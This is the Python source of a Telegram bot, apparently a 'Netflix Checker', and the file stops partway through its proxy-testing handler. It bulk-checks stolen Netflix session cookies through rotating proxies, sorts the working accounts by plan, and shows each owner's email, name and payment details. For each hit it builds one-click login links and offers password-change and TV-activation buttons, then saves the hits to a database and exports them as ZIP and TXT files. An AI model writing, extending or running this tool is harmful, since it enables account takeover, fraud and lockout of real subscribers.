"""bot.py — Telegram Premium UI with cookie + Quick Login (PC / Phone / TV)."""

import asyncio
import contextlib
import html
import io
import json
import logging
import os
import re
import sqlite3
import threading
import time
import zipfile
from dataclasses import dataclass, field
from datetime import datetime
from pathlib import Path
from urllib.parse import quote

from telegram import (
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    ReplyKeyboardMarkup,
    Update,
)
from telegram.constants import ParseMode
from telegram.error import BadRequest, RetryAfter, TelegramError
from telegram.ext import (
    ApplicationBuilder,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

from proxy import (
    ProxyPool,
    check_proxy,
    is_proxy_list_text,
    parse_proxies_from_text,
    parse_proxy,
    test_proxies_parallel,
)

from checker import (
    CheckResult,
    auto_parse_cookies,
    build_results_txt,
    build_results_zip,
    change_password,
    check_with_retry,
    country_flag,
    country_label,
    extract_all_cookies_from_text,
    format_clean_cookie,
    init_db,
    save_hit_db,
    tv_activate,
)

# ==================== CONFIG ====================

TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN", "").strip()
ALLOWED_USER_IDS = {
    int(x)
    for x in os.environ.get("ALLOWED_USER_IDS", "").replace(" ", "").split(",")
    if x.strip().isdigit()
}

DATA_DIR = Path(os.environ.get("DATA_DIR", "./data"))
DATA_DIR.mkdir(parents=True, exist_ok=True)
DB_PATH = str(DATA_DIR / "hits.db")

MAX_THREADS = int(os.environ.get("MAX_THREADS", "100"))
DEFAULT_THREADS = int(os.environ.get("DEFAULT_THREADS", "20"))
DEFAULT_RETRIES = int(os.environ.get("DEFAULT_RETRIES", "3"))
MAX_COOKIES_PER_JOB = int(os.environ.get("MAX_COOKIES_PER_JOB", "50000"))
CHECK_TIMEOUT = int(os.environ.get("CHECK_TIMEOUT", "120"))

logging.basicConfig(
    format="%(asctime)s %(levelname)s %(name)s: %(message)s",
    level=os.environ.get("LOG_LEVEL", "INFO"),
)
log = logging.getLogger("nftg")

# ==================== MENU ====================

MENU_CHECK = "🍿 Check Cookies"
MENU_PROXIES = "🌐 Proxies"
MENU_SETTINGS = "⚙️ Settings"
MENU_STATUS = "📊 Status"
MENU_HITS = "🏆 Hits"
MENU_EXPORT = "📥 Export"
MENU_TV = "📺 TV Activate"
MENU_PASSWORD = "🔐 Password"
MENU_HELP = "❓ Help"

MENU_BUTTONS = {
    MENU_CHECK, MENU_PROXIES, MENU_SETTINGS, MENU_STATUS,
    MENU_HITS, MENU_EXPORT, MENU_TV, MENU_PASSWORD, MENU_HELP,
}

REPLY_KEYBOARD = ReplyKeyboardMarkup(
    [
        [MENU_CHECK, MENU_PROXIES],
        [MENU_SETTINGS, MENU_STATUS],
        [MENU_HITS, MENU_EXPORT],
        [MENU_TV, MENU_PASSWORD],
        [MENU_HELP],
    ],
    resize_keyboard=True,
    input_field_placeholder="Paste cookie / proxies or send .txt/.zip…",
)

# ==================== STATE ====================

class State:
    def __init__(self):
        self.flows = {}
        self.jobs = {}
        self.jobs_by_no = {}
        self.last_job = {}
        self.proxy_pool = ProxyPool()
        self.loaded_proxies = []
        self.hits = {}
        self.hit_counter = 0
        self.hit_order = []
        self.default_threads = DEFAULT_THREADS
        self.default_retries = DEFAULT_RETRIES

    def add_hit(self, result: CheckResult) -> int:
        self.hit_counter += 1
        hid = self.hit_counter
        self.hits[hid] = result
        self.hit_order.append(hid)
        if len(self.hit_order) > 2000:
            old = self.hit_order[:1000]
            self.hit_order = self.hit_order[1000:]
            for k in old:
                self.hits.pop(k, None)
        return hid

    def get_hit(self, hid: int):
        return self.hits.get(hid)

    def recent_hits_with_ids(self, n: int = 30):
        out = []
        for h in reversed(self.hit_order[-n:]):
            if h in self.hits:
                out.append((h, self.hits[h]))
        return out


ST = State()


@dataclass
class CheckJob:
    chat_id: int
    cookies: list
    threads: int
    retries: int
    proxy_pool: ProxyPool
    mode: str = "single"
    bulk_file: bool = False
    stop: threading.Event = field(default_factory=threading.Event)
    done: bool = False
    results: list = field(default_factory=list)
    total: int = 0
    checked: int = 0
    active: int = 0
    on_hold: int = 0
    free: int = 0
    invalid: int = 0
    error: int = 0
    blocked: int = 0
    bad: int = 0
    ultra: int = 0
    premium: int = 0
    standard: int = 0
    basic: int = 0
    other: int = 0
    started: float = 0.0
    message_id: int = None
    job_no: int = 0
    last_error: str = ""

    def __post_init__(self):
        self.total = len(self.cookies)


# ==================== AUTH ====================

def restricted(func):
    async def wrapper(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
        u = update.effective_user
        c = update.effective_chat
        m = update.effective_message
        if not u or not c:
            return
        if c.type not in ("private", "group", "supergroup"):
            if m:
                await m.reply_text("💬 Unsupported chat type.")
            return
        if ALLOWED_USER_IDS and u.id not in ALLOWED_USER_IDS:
            if m:
                await m.reply_text(
                    f"🚫 <b>Access denied.</b>\n\nYour ID: <code>{u.id}</code>",
                    parse_mode=ParseMode.HTML,
                )
            return
        return await func(update, ctx)

    wrapper.__name__ = func.__name__
    return wrapper


# ==================== FORMATTING ====================

def esc(v) -> str:
    return html.escape(str(v), quote=False)


def esc_url(v) -> str:
    return html.escape(str(v), quote=True)


def fmt_duration(seconds: float) -> str:
    s = max(0, int(seconds))
    if s < 60:
        return f"{s}s"
    if s < 3600:
        return f"{s // 60}m {s % 60:02d}s"
    return f"{s // 3600}h {(s % 3600) // 60}m"


def progress_bar(pct: float, width: int = 20) -> str:
    filled = max(0, min(width, int(round(width * pct / 100))))
    return "█" * filled + "░" * (width - filled)


def _tier_badge(tier: str) -> str:
    return {
        "ULTRA_PREMIUM": "👑 ULTRA PREMIUM",
        "PREMIUM": "⭐ PREMIUM",
        "STANDARD": "✳️ STANDARD",
        "BASIC": "✴️ BASIC",
    }.get(tier, f"🔸 {tier}")


def _nftoken_of(r: CheckResult) -> str:
    tok = getattr(r, "nftoken", None)
    if tok and str(tok).strip() not in ("N/A", "", "None"):
        return str(tok).strip()

    for u in (
        getattr(r, "pc_url", ""),
        getattr(r, "phone_url", ""),
        getattr(r, "login_url", ""),
    ):
        if u and "nftoken=" in u:
            val = u.split("nftoken=", 1)[1].split("&", 1)[0]
            if val:
                return val
    return ""


def _encode_token(token: str) -> str:
    token = (token or "").strip()
    if not token:
        return ""
    if "%" in token:
        return token
    return quote(token, safe="")


def _build_nft_url(base: str, r: CheckResult) -> str:
    tok = _nftoken_of(r)
    if not tok:
        return ""
    return f"{base}?nftoken={_encode_token(tok)}"


def _pc_login_url(r: CheckResult) -> str:
    url = _build_nft_url("https://netflix.com/login", r)
    if url:
        return url
    if r.login_url and r.login_url != "N/A" and "login" not in r.login_url:
        return r.login_url
    return "https://www.netflix.com/login"


def _mob_login_url(r: CheckResult) -> str:
    url = _build_nft_url("https://netflix.com/login", r)
    if url:
        return url
    return "https://www.netflix.com/unsupported"


def _tv_login_url(r: CheckResult) -> str:
    url = _build_nft_url("https://www.netflix.com/tv2", r)
    if url:
        return url
    return "https://www.netflix.com/tv"


def progress_text(job: CheckJob) -> str:
    elapsed = max(time.monotonic() - job.started, 0.001)
    rate_min = (job.checked / elapsed) * 60
    pct = (job.checked / job.total * 100) if job.total else 0

    lines = [
        f"⏳ <b>Checking cookies…</b>  <b>{pct:.0f}%</b> ({job.checked}/{job.total})",
        f"<code>{progress_bar(pct, 20)}</code>",
        "",
        f"⚡ <b>{fmt_duration(elapsed)}</b> • <b>{rate_min:.1f} acc/min</b>",
        "────────────────────",
        f"✅ Hits: <b>{job.active}</b>   |  ❌ Invalid: <b>{job.invalid}</b>",
        f"⏸️ Hold: <b>{job.on_hold}</b>    |  ⚠️ Errors: <b>{job.error}</b>",
        f"🔓 Free: <b>{job.free}</b>    |  🚫 Blocked: <b>{job.blocked}</b>",
        "────────────────────",
        f"👥 Workers: <b>{job.threads}</b>  •  🔄 Retries: <b>{job.retries}</b>",
    ]
    if job.proxy_pool.has:
        alive = len(job.proxy_pool)
        total_p = getattr(job.proxy_pool, "initial_total", alive) or alive
        dead = max(0, total_p - alive)
        lines.append(f"🌐 Proxies: <b>{alive}/{total_p}</b> ({dead} dead)")
    else:
        lines.append("🌐 Proxies: <b>direct</b> ⚠️")
    if job.last_error:
        lines.append(f"⚠️ Last: <code>{esc(job.last_error[:90])}</code>")
    return "\n".join(lines)


def summary_text(job: CheckJob) -> str:
    elapsed = max(time.monotonic() - job.started, 0.001) if job.started else 0.0
    rate_min = (job.checked / elapsed * 60) if elapsed > 0 else 0.0
    pct = (job.checked / job.total * 100) if job.total else 100
    stopped = " (Stopped)" if job.stop.is_set() else ""

    premium_total = job.premium + job.ultra
    invalid_total = job.invalid + job.bad + job.error + job.blocked

    lines = [
        f"✅ <b>Done!{stopped}</b>  <b>{pct:.0f}%</b> ({job.checked}/{job.total})",
        f"<code>{progress_bar(pct, 20)}</code>",
        "",
        f"⚡ <b>{fmt_duration(elapsed)}</b> • <b>{rate_min:.1f} acc/min</b>",
        "────────────────────",
        "📊 <b>Bulk Check — Summary</b>",
        "",
        f"✅ Hits (Active): <b>{job.active}</b>  ·  🌟 Premium: <b>{premium_total}</b>",
        f"⏸️ On Hold: {job.on_hold} <i>(not hits)</i>",
        f"🔓 Free: {job.free}",
        f"❌ Invalid/Expired: {invalid_total}",
        "",
        f"💎 Breakdown: 👑{job.ultra} ⭐{job.premium} ✳️{job.standard} ✴️{job.basic} 🔸{job.other}",
    ]
    if job.last_error:
        lines.extend(["", f"⚠️ Last error: <code>{esc(job.last_error[:150])}</code>"])
    if not job.proxy_pool.has:
        lines.extend(["", "💡 <i>No proxy loaded — direct requests may be blocked by Netflix.</i>"])
    return "\n".join(lines)


def format_nonhit(r: CheckResult) -> str:
    icon = {
        "EXPIRED": "🔴", "INVALID": "🔴",
        "BLOCKED": "🚫", "ERROR": "⚠️",
    }.get((r.status or "").upper(), "⚪️")
    return (
        f"{icon} <b>{esc(r.status)}</b>\n"
        "────────────────────\n"
        f"📧 {esc(r.email)}\n"
        f"📝 {esc(r.msg or '')}\n\n"
        f"🍪 <code>{esc((r.cookie or '')[:1200])}</code>"
    )


def hit_keyboard(hid: int, r: CheckResult) -> InlineKeyboardMarkup:
    pc_url = _pc_login_url(r)
    mob_url = _mob_login_url(r)
    tv_url = _tv_login_url(r)
    return InlineKeyboardMarkup(
        [
            [
                InlineKeyboardButton("💻 PC Login", url=pc_url),
                InlineKeyboardButton("📱 Phone Login", url=mob_url),
            ],
            [
                InlineKeyboardButton("📺 TV Login", url=tv_url),
                InlineKeyboardButton("🔐 PW", callback_data=f"h:pw:{hid}"),
            ],
            [
                InlineKeyboardButton("📺 TV Code", callback_data=f"h:tv:{hid}"),
            ],
        ]
    )


def format_hit(r: CheckResult) -> str:
    icon = {"HIT": "🟢", "ON_HOLD": "🟡", "FREE": "🔵"}.get(r.status, "⚪️")
    badge = _tier_badge(r.tier)
    cd = country_label(r.country_code, r.country_name)

    lines = [
        f"{icon} <b>{esc(r.status)}</b>  •  {badge}",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━",
        f"📧 <code>{esc(r.email)}</code>",
        f"🌍 {esc(cd)}",
    ]
    if r.owner_name not in ("N/A", "", "Unknown"):
        lines.append(f"👤 {esc(r.owner_name)}")
    if r.plan and r.plan not in ("UNKNOWN", "N/A", "Unknown"):
        lines.append(f"🎬 Plan: <b>{esc(r.plan)}</b>")
    if r.price not in ("Unknown", "N/A", ""):
        nxt = (
            f"  ·  next {esc(r.next_billing)}"
            if r.next_billing not in ("Unknown", "N/A", "")
            else ""
        )
        lines.append(f"💳 Price: <b>{esc(r.price)}</b>{nxt}")
    if r.video_quality not in ("N/A", ""):
        lines.append(f"📺 Quality: <b>{esc(r.video_quality)}</b> × {esc(r.screens)} screens")
    if r.profiles:
        plural = "profile" if r.profiles == 1 else "profiles"
        pnames = ""
        if r.profile_names and r.profile_names != "N/A":
            pnames = f": <i>{esc(r.profile_names[:70])}</i>"
        lines.append(f"👥 {r.profiles} {plural}{pnames}")
    if r.extra_members:
        lines.append(f"➕ Extra members: {r.extra_members}")
    if r.card_display not in ("N/A", ""):
        lines.append(f"🏦 Payment: {esc(r.card_display)}")
    if r.member_since not in ("Unknown", "N/A", ""):
        lines.append(f"🗓 Member since: {esc(r.member_since)}")
    if r.member_status and r.member_status != "N/A":
        lines.append(f"📌 Status: <code>{esc(r.member_status)}</code>")

    cookie_str = r.cookie or ""
    if cookie_str:
        c = cookie_str[:1800]
        lines.append("")
        lines.append(f"🍪 <code>{esc(c)}{'…' if len(cookie_str) > 1800 else ''}</code>")

    pc_url = _pc_login_url(r)
    mob_url = _mob_login_url(r)
    tv_url = _tv_login_url(r)

    lines.extend([
        "",
        "🔗 <b>Quick Login</b>",
        f'💻 PC: <a href="{esc_url(pc_url)}">Open PC Login</a>',
        f'📱 Phone: <a href="{esc_url(mob_url)}">Open Phone Login</a>',
        f'📺 TV: <a href="{esc_url(tv_url)}">Open TV Login</a>',
    ])

    return "\n".join(lines)


async def extract_raw_texts(msg) -> list:
    if not msg:
        return []
    texts = []
    if msg.document:
        doc = msg.document
        name = (doc.file_name or "").lower()
        mime = doc.mime_type or ""
        allowed = (
            name.endswith((".txt", ".json", ".csv", ".zip", ".log"))
            or mime.startswith("text/")
            or "json" in mime
        )
        if not allowed:
            return []
        if doc.file_size and doc.file_size > 25 * 1024 * 1024:
            return []
        data = await (await doc.get_file()).download_as_bytearray()
        b = bytes(data)
        if name.endswith(".zip"):
            try:
                with zipfile.ZipFile(io.BytesIO(b), "r") as z:
                    for info in z.infolist():
                        if info.is_dir():
                            continue
                        fn = info.filename.lower()
                        if fn.endswith((".txt", ".json", ".csv", ".log")):
                            texts.append(z.read(info.filename).decode("utf-8-sig", "ignore"))
            except Exception as exc:
                log.warning("zip parse failed: %s", exc)
        else:
            texts.append(b.decode("utf-8-sig", "ignore"))
    if msg.text:
        texts.append(msg.text)
    if msg.caption and msg.caption != (msg.text or ""):
        texts.append(msg.caption)
    return texts


async def extract_cookies_from_msg(msg) -> list:
    texts = await extract_raw_texts(msg)
    cookies = []
    for t in texts:
        cookies.extend(extract_all_cookies_from_text(t))
    return dedupe(cookies)


def dedupe(items):
    seen, out = set(), []
    for x in items:
        x = (x or "").strip()
        if x and x not in seen:
            seen.add(x)
            out.append(x)
    return out


async def send_results_zip(bot, chat_id: int, results: list, job_no: int = 0, caption: str = ""):
    pack = [r for r in results if r.status in ("HIT", "ON_HOLD", "FREE")]
    if not pack:
        return False
    buf = build_results_zip(pack)
    buf.seek(0)
    fname = f"Hits_Netflix_{job_no or int(time.time())}.zip"
    with contextlib.suppress(TelegramError):
        await bot.send_document(
            chat_id,
            document=buf,
            filename=fname,
            caption=caption or f"📦 <b>{len(pack)}</b> accounts (ZIP + flags + PC/TV/MOB links)",
            parse_mode=ParseMode.HTML,
        )
        return True
    return False


async def send_results_txt(bot, chat_id: int, results: list, job_no: int = 0, caption: str = ""):
    pack = [r for r in results if r.status in ("HIT", "ON_HOLD", "FREE")]
    if not pack:
        return False
    data = build_results_txt(pack)
    buf = io.BytesIO(data)
    fname = f"Hits_Netflix_{job_no or int(time.time())}.txt"
    with contextlib.suppress(TelegramError):
        await bot.send_document(
            chat_id,
            document=buf,
            filename=fname,
            caption=caption or f"📄 <b>{len(pack)}</b> accounts (TXT + flags + PC/TV/MOB links)",
            parse_mode=ParseMode.HTML,
        )
        return True
    return False


async def _send_normal_cards(bot, chat_id: int, results: list):
    to_send = [r for r in results if r.status in ("HIT", "ON_HOLD")]
    if not to_send:
        to_send = [r for r in results if r.status == "FREE"]
    if not to_send:
        with contextlib.suppress(TelegramError):
            await bot.send_message(chat_id, "No HIT/ON_HOLD results to send as normal cards.")
        return

    for r in to_send:
        hid = ST.add_hit(r)
        try:
            await bot.send_message(
                chat_id,
                format_hit(r),
                parse_mode=ParseMode.HTML,
                disable_web_page_preview=True,
                reply_markup=hit_keyboard(hid, r),
            )
        except RetryAfter as e:
            await asyncio.sleep(float(e.retry_after) + 1)
            with contextlib.suppress(TelegramError):
                await bot.send_message(
                    chat_id,
                    format_hit(r),
                    parse_mode=ParseMode.HTML,
                    reply_markup=hit_keyboard(hid, r),
                )
        except TelegramError as e:
            log.warning("normal send failed: %s", e)
        await asyncio.sleep(0.55)


# ==================== JOB RUNNER ====================

async def _progress_reporter(bot, chat_id: int, job: CheckJob):
    while not job.done:
        await asyncio.sleep(2.2)
        if not job.message_id:
            continue
        try:
            await bot.edit_message_text(
                progress_text(job),
                chat_id=chat_id,
                message_id=job.message_id,
                parse_mode=ParseMode.HTML,
                disable_web_page_preview=True,
            )
        except RetryAfter:
            pass
        except (BadRequest, TelegramError):
            pass
        except Exception as exc:
            log.warning("progress error: %s", exc)


async def _run_job(bot, job: CheckJob):
    job.started = time.monotonic()
    reporter = asyncio.create_task(_progress_reporter(bot, job.chat_id, job))

    ck_queue = asyncio.Queue()
    for c in job.cookies:
        ck_queue.put_nowait(c)

    if job.message_id:
        with contextlib.suppress(TelegramError):
            await bot.edit_message_text(
                progress_text(job),
                chat_id=job.chat_id,
                message_id=job.message_id,
                parse_mode=ParseMode.HTML,
                disable_web_page_preview=True,
            )

    async def worker():
        while True:
            try:
                cookie = ck_queue.get_nowait()
            except asyncio.QueueEmpty:
                return
            if job.stop.is_set():
                return

            try:
                result = await asyncio.wait_for(
                    asyncio.to_thread(
                        check_with_retry, cookie, job.proxy_pool,
                        job.retries, job.stop,
                    ),
                    timeout=CHECK_TIMEOUT,
                )
            except asyncio.TimeoutError:
                result = CheckResult(
                    status="ERROR",
                    msg=f"Timeout after {CHECK_TIMEOUT}s",
                    cookie=format_clean_cookie(cookie),
                )
            except Exception as e:
                result = CheckResult(
                    status="ERROR",
                    msg=f"{type(e).__name__}: {e}",
                    cookie=format_clean_cookie(cookie),
                )

            job.checked += 1
            job.results.append(result)
            st = (result.status or "ERROR").upper()

            if st == "HIT":
                job.active += 1
                if result.tier == "ULTRA_PREMIUM":
                    job.ultra += 1
                elif result.tier == "PREMIUM":
                    job.premium += 1
                elif result.tier == "STANDARD":
                    job.standard += 1
                elif result.tier == "BASIC":
                    job.basic += 1
                else:
                    job.other += 1
                save_hit_db(result, DB_PATH)
            elif st == "ON_HOLD":
                job.on_hold += 1
                if result.tier == "ULTRA_PREMIUM":
                    job.ultra += 1
                elif result.tier == "PREMIUM":
                    job.premium += 1
                elif result.tier == "STANDARD":
                    job.standard += 1
                elif result.tier == "BASIC":
                    job.basic += 1
                else:
                    job.other += 1
                save_hit_db(result, DB_PATH)
            elif st == "FREE":
                job.free += 1
                if result.tier == "ULTRA_PREMIUM":
                    job.ultra += 1
                elif result.tier == "PREMIUM":
                    job.premium += 1
                elif result.tier == "STANDARD":
                    job.standard += 1
                elif result.tier == "BASIC":
                    job.basic += 1
                else:
                    job.other += 1
                save_hit_db(result, DB_PATH)
            elif st in ("EXPIRED", "INVALID"):
                job.invalid += 1
                job.last_error = f"{st}: {result.msg}"
            elif st == "BLOCKED":
                job.blocked += 1
                job.last_error = f"BLOCKED: {result.msg}"
            elif st == "ERROR":
                job.error += 1
                job.last_error = result.msg or "ERROR"
            else:
                job.bad += 1
                job.last_error = result.msg or st

            if job.message_id:
                with contextlib.suppress(TelegramError):
                    await bot.edit_message_text(
                        progress_text(job),
                        chat_id=job.chat_id,
                        message_id=job.message_id,
                        parse_mode=ParseMode.HTML,
                        disable_web_page_preview=True,
                    )

    workers = [asyncio.create_task(worker()) for _ in range(job.threads)]
    try:
        await asyncio.gather(*workers, return_exceptions=True)
    finally:
        job.done = True
        reporter.cancel()
        with contextlib.suppress(BaseException):
            await reporter

    ST.last_job[job.chat_id] = job
    ST.jobs_by_no[job.job_no] = job
    if len(ST.jobs_by_no) > 50:
        for k in list(ST.jobs_by_no.keys())[:-50]:
            ST.jobs_by_no.pop(k, None)

    try:
        if job.mode == "single":
            r = job.results[0] if job.results else CheckResult(status="ERROR", msg="No result")
            if r.status in ("HIT", "ON_HOLD", "FREE"):
                hid = ST.add_hit(r)
                text = format_hit(r)
                kb = hit_keyboard(hid, r)
            else:
                text = format_nonhit(r)
                kb = None
            if job.message_id:
                await bot.edit_message_text(
                    text,
                    chat_id=job.chat_id,
                    message_id=job.message_id,
                    parse_mode=ParseMode.HTML,
                    disable_web_page_preview=True,
                    reply_markup=kb,
                )
            else:
                await bot.send_message(
                    job.chat_id, text,
                    parse_mode=ParseMode.HTML,
                    disable_web_page_preview=True,
                    reply_markup=kb,
                )
            return

        pack = [r for r in job.results if r.status in ("HIT", "ON_HOLD", "FREE")]
        text = summary_text(job)
        kb = InlineKeyboardMarkup(
            [
                [
                    InlineKeyboardButton("📦 ZIP", callback_data=f"res:zip:{job.job_no}"),
                    InlineKeyboardButton("📄 TXT", callback_data=f"res:txt:{job.job_no}"),
                ],
                [
                    InlineKeyboardButton("📋 Normal Cards", callback_data=f"res:normal:{job.job_no}"),
                ],
            ]
        )
        if job.message_id:
            await bot.edit_message_text(
                text,
                chat_id=job.chat_id,
                message_id=job.message_id,
                parse_mode=ParseMode.HTML,
                disable_web_page_preview=True,
                reply_markup=kb,
            )
        else:
            await bot.send_message(
                job.chat_id, text,
                parse_mode=ParseMode.HTML,
                reply_markup=kb,
            )

        if pack:
            await send_results_zip(
                bot,
                job.chat_id,
                pack,
                job_no=job.job_no,
                caption=(
                    f"📦 <b>Hits_Netflix_{job.job_no}.zip</b>\n"
                    f"Checked: <b>{job.total}</b> · Hits: <b>{job.active}</b>\n"
                    f"Flags + PC/TV/MOB login links inside"
                ),
            )
            await send_results_txt(
                bot,
                job.chat_id,
                pack,
                job_no=job.job_no,
                caption=(
                    f"📄 <b>Hits_Netflix_{job.job_no}.txt</b>\n"
                    f"Checked: <b>{job.total}</b> · Hits: <b>{job.active}</b>\n"
                    f"Flags + cookies + PC/TV/MOB login links"
                ),
            )
    except Exception as exc:
        log.exception("final send failed: %s", exc)
        with contextlib.suppress(TelegramError):
            await bot.send_message(
                job.chat_id,
                f"⚠️ Finished but final export failed: <code>{esc(exc)}</code>",
                parse_mode=ParseMode.HTML,
            )


async def launch_job(update, ctx, cookies, mode="single", bulk_file=False):
    chat_id = update.effective_chat.id
    msg = update.effective_message
    existing = ST.jobs.get(chat_id)
    if existing and not existing.done:
        await msg.reply_text(
            "⚠️ A job is already running here.\n"
            "Use /stop to cancel it first, or /status to view progress."
        )
        return
    cookies = dedupe(cookies)[:MAX_COOKIES_PER_JOB]
    if not cookies:
        await msg.reply_text("❌ No usable cookies found.")
        return

    if len(cookies) == 1 and not bulk_file:
        mode = "single"
    else:
        mode = "bulk"

    job_no = int(time.time()) % 10000
    job = CheckJob(
        chat_id=chat_id,
        cookies=cookies,
        threads=min(ST.default_threads, MAX_THREADS),
        retries=ST.default_retries,
        proxy_pool=ST.proxy_pool,
        mode=mode,
        bulk_file=bulk_file,
        job_no=job_no,
    )
    ST.jobs[chat_id] = job

    proxy_note = f"<b>{len(job.proxy_pool)}</b>" if job.proxy_pool.has else "<b>direct</b> ⚠️"
    mode_label = "Single (chat)" if mode == "single" else "Bulk (ZIP + TXT + flags)"
    status = await msg.reply_text(
        "🚀 <b>Check Started</b>\n"
        "────────────────────\n"
        f"📦 Mode: <b>{mode_label}</b>\n"
        f"🍪 Cookies: <b>{job.total}</b>\n"
        f"👥 Workers: <b>{job.threads}</b>\n"
        f"🔄 Retries: <b>{job.retries}</b>\n"
        f"🌐 Proxies: {proxy_note}\n"
        f"⏱ Timeout/item: <b>{CHECK_TIMEOUT}s</b>",
        parse_mode=ParseMode.HTML,
    )
    job.message_id = status.message_id
    asyncio.create_task(_run_job(ctx.bot, job))


# ==================== COMMANDS ====================

def main_menu_text() -> str:
    return (
        "🍿 <b>Netflix Checker v8.2 — Premium UI</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        "📋 <b>Paste single cookie</b> → sends HIT card in chat\n"
        "📁 <b>Send .txt / .json / .zip</b> → auto ZIP + TXT + flags + links\n"
        "🌐 <b>Paste proxy list</b> directly to test & load\n"
        "💬 Or reply with <code>/check</code>\n\n"
        f"⚙️ Workers: <b>{ST.default_threads}</b>  ·  "
        f"Retries: <b>{ST.default_retries}</b>  ·  "
        f"Proxies: <b>{len(ST.proxy_pool) or 'direct'}</b>\n\n"
        "👇 <i>Use the menu below</i>"
    )


async def cmd_start(update, ctx):
    await update.effective_message.reply_text(
        main_menu_text(),
        parse_mode=ParseMode.HTML,
        reply_markup=REPLY_KEYBOARD,
        disable_web_page_preview=True,
    )


async def cmd_help(update, ctx):
    await cmd_start(update, ctx)


async def cmd_id(update, ctx):
    u = update.effective_user
    mode = "🔓 Open to all users" if not ALLOWED_USER_IDS else "🔒 Restricted"
    await update.effective_message.reply_text(
        f"👤 <b>Your Info</b>\n"
        "────────────────────\n"
        f"User ID: <code>{u.id}</code>\n"
        f"Chat ID: <code>{update.effective_chat.id}</code>\n"
        f"Name: {esc(u.first_name)} {esc(u.last_name or '')}\n"
        f"Username: @{esc(u.username) if u.username else '—'}\n\n"
        f"Bot mode: <b>{mode}</b>",
        parse_mode=ParseMode.HTML,
    )


@restricted
async def cmd_check(update, ctx):
    msg = update.effective_message
    cookies = []
    if msg.reply_to_message:
        cookies = await extract_cookies_from_msg(msg.reply_to_message)
    if not cookies and ctx.args:
        raw = " ".join(ctx.args)
        cookies = extract_all_cookies_from_text(raw)
    if not cookies:
        await msg.reply_text(
            "💡 <b>How to start a check</b>\n"
            "────────────────────\n\n"
            "• Paste single cookie → HIT card in chat\n"
            "• Send <code>.txt</code> / <code>.json</code> / <code>.zip</code> → ZIP + TXT + flags\n"
            "• Reply with <code>/check</code>",
            parse_mode=ParseMode.HTML,
        )
        return
    mode = "single" if len(cookies) == 1 else "bulk"
    await launch_job(update, ctx, cookies, mode=mode)


@restricted
async def cmd_status(update, ctx):
    job = ST.jobs.get(update.effective_chat.id)
    if not job:
        await update.effective_message.reply_text("📊 No job running in this chat.")
        return
    await update.effective_message.reply_text(
        progress_text(job),
        parse_mode=ParseMode.HTML,
        disable_web_page_preview=True,
    )


@restricted
async def cmd_stop(update, ctx):
    job = ST.jobs.get(update.effective_chat.id)
    if not job or job.done:
        await update.effective_message.reply_text("Nothing running.")
        return
    job.stop.set()
    await update.effective_message.reply_text(
        "🛑 <b>Stopping…</b>\n<i>In-flight checks will finish first.</i>",
        parse_mode=ParseMode.HTML,
    )


@restricted
async def cmd_cancel(update, ctx):
    uid = update.effective_user.id
    if uid in ST.flows:
        ST.flows.pop(uid, None)
        await update.effective_message.reply_text("✅ Flow cancelled.")
    else:
        await update.effective_message.reply_text("Nothing to cancel.")


@restricted
async def cmd_threads(update, ctx):
    if not ctx.args or not ctx.args[0].isdigit():
        await update.effective_message.reply_text(
            f"👥 <b>Workers</b>: {ST.default_threads} / max {MAX_THREADS}\n"
            f"Usage: <code>/threads 30</code>",
            parse_mode=ParseMode.HTML,
        )
        return
    ST.default_threads = max(1, min(int(ctx.args[0]), MAX_THREADS))
    await update.effective_message.reply_text(
        f"✅ Workers set to <b>{ST.default_threads}</b>",
        parse_mode=ParseMode.HTML,
    )


@restricted
async def cmd_retries(update, ctx):
    if not ctx.args or not ctx.args[0].isdigit():
        await update.effective_message.reply_text(
            f"🔄 <b>Retries</b>: {ST.default_retries}\n"
            f"Usage: <code>/retries 5</code>",
            parse_mode=ParseMode.HTML,
        )
        return
    ST.default_retries = max(1, min(int(ctx.args[0]), 10))
    await update.effective_message.reply_text(
        f"✅ Retries set to <b>{ST.default_retries}</b>",
        parse_mode=ParseMode.HTML,
    )


# ==================== PROXIES ====================

async def _handle_proxy_text(update, ctx, raw: str, merge: bool = True):
    msg = update.effective_message
    proxies = parse_proxies_from_text(raw)
    if not proxies:
        await msg.reply_text("❌ No valid proxies found.")
        return

    total = len(proxies)
    workers = min(60, max(4, total))
    start_time = time.monotonic()

    progress = {
        "done": 0, "total": total, "alive": 0, "dead": 0, "last_msg": "starting…"
    }

    status = await msg.reply_text(
        f"🌐 <b>Testing proxies…</b>  <b>0%</b> (0/{total})\n"
        f"<code>{progress_bar(0, 20)}</code>\n\n"
        f"⚡ <b>0s</b> • <b>0.0 px/min</b>\n"
        "────────────────────\n"
        f"✅ Alive: <b>0</b>   |  ❌ Dead: <b>0</b>\n"
        "────────────────────\n"
        f"👥 Workers: <b>{workers}</b>  •  🎯 Total: <b>{total}</b>",
        parse_mode=ParseMode.HTML,
    )

    stop_reporter = asyncio.Event()

    def on_progress(done, total_n, alive, dead, last_msg):
        progress["done"] = done
        progress["total"] = total_n
        progress["alive"] = alive
        progress["dead"] = dead
        progress["last_msg"] = last_msg

    async def reporter():
        while not stop_reporter.is_set():
            try:
                await asyncio.wait_for(stop_reporter.wait(), timeout=2.0)
                break
            except asyncio.TimeoutError:
                pass
            d = progress["done"]
            t = max(1, progress["total"])
            pct = d / t * 100
            elapsed = max(time.monotonic() - start_time, 0.001)
            rate = (d / elapsed) * 60
            with contextlib.suppress(TelegramError):
                await status.edit_text(
                    f"🌐 <b>Testing proxies…</b>  <b>{pct:.0f}%</b> ({d}/{t})\n"
                    f"<code>{progress_bar(pct, 20)}</code>\n\n"
                    f"⚡ <b>{fmt_duration(elapsed)}</b> • <b>{rate:.1f} px/min</b>\n"
                    "────────────────────\n"
                    f"✅ Alive: <b>{progress['alive']}</b>   |  ❌ Dead: <b>{progress['dead']}</b>\n"
                    "────────────────────\n"
                    f"👥 Workers: <b>{workers}</b>  •  🎯 Total: <b>{t}</b>\n"
                    f"⚠️ Last: <code>{esc(str(progress['last_msg'])[:80])}</code>",
                    parse_mode=ParseMode.HTML,
                )

    rep_task = asyncio.create_task(reporter())
    try:
        working = await asyncio.to_thread(test_proxies_parallel, proxies, on_progress)
    finally:
        stop_reporter.set()
        with contextlib.suppress(BaseException):
            await rep_task

